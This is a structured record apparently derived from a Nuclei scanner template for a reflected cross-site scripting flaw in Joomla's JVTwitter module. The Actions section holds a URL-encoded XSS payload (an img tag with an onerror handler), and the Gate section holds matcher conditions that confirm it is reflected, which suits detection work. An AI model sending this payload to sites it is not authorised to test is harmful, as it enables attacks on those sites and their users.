# Slot: bb3f1befabb9b283
## Domain
security/nuclei/medium

## Invariant
Joomla JVTwitter - Cross-Site Scripting

## Context
tags: joomla, jvtwitter, xss, vuln
cwe: CWE-79, CWE-83
provenance: nuclei-templates/http/vulnerabilities/joomla/joomla-jvtwitter-xss.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/modules/mod_jvtwitter/jvtwitter.php?id=%22%3E%3Cimg%20src=x%20onerror=prompt(document.domain);%3E', '{{BaseURL}}/modules/mod_jvtwitter/jvtwitter.php?id=']

## Gate
- dsl part=body values=['status_code_1 == 200', 'contains(content_type_1, "text/html")', 'contains(body_1, "><img src=x onerror=prompt(document.domain)")', 'contains(body_2,"{\\"rs\\":\\"0")'] cond=and

## Embedding
6u8ABB4K+/7+/gcD/Q0aAvAbBAMTAhDg9RAI7vzP/PLs/AMT7/8DEREB+fvy7vgE+wQJAQH/CfgTHvkK8xDHIAYFAvn0BwMF8h8LCgDyAAXvAfvy/wgDHBMJ8/cr9ub+Dv3/fPoS/f0NAfXhCAf8+Bjb9+AD+QYFAv0X/hAS+RL7D+8FEg71BfwJCu/88AD4CRfwCAL3AyXu/u4U/AAI///tCS4HzgAKEfbqCf7q8wMJEA0QBureKwAB8uj8/fby9P4UD/wKDOkpHPcM6PwU6QMH5wgE+OEI7SUfEd//4YHw9gbq8QLz+QwbBujL9QgS7/sA9vHz6QUEMhUI9QYQ/uER/f8LBwX1/QLbA/P96hnuEAXzEQ8K+PsBBxAU9/EP8gn/HfjxIAYKBwvi6PMPCQMO+QIQ6QMb/vH07wMR/6MBCgvp9RXh7w8KDgL+CRIWBwIG+gRJFv8H7wUL9+MAHw0T+gP1C//qCfX0BOcI/xXuBA31AQsNA+/89gcBAw/n

## Metadata
- source: marked
- severity: medium
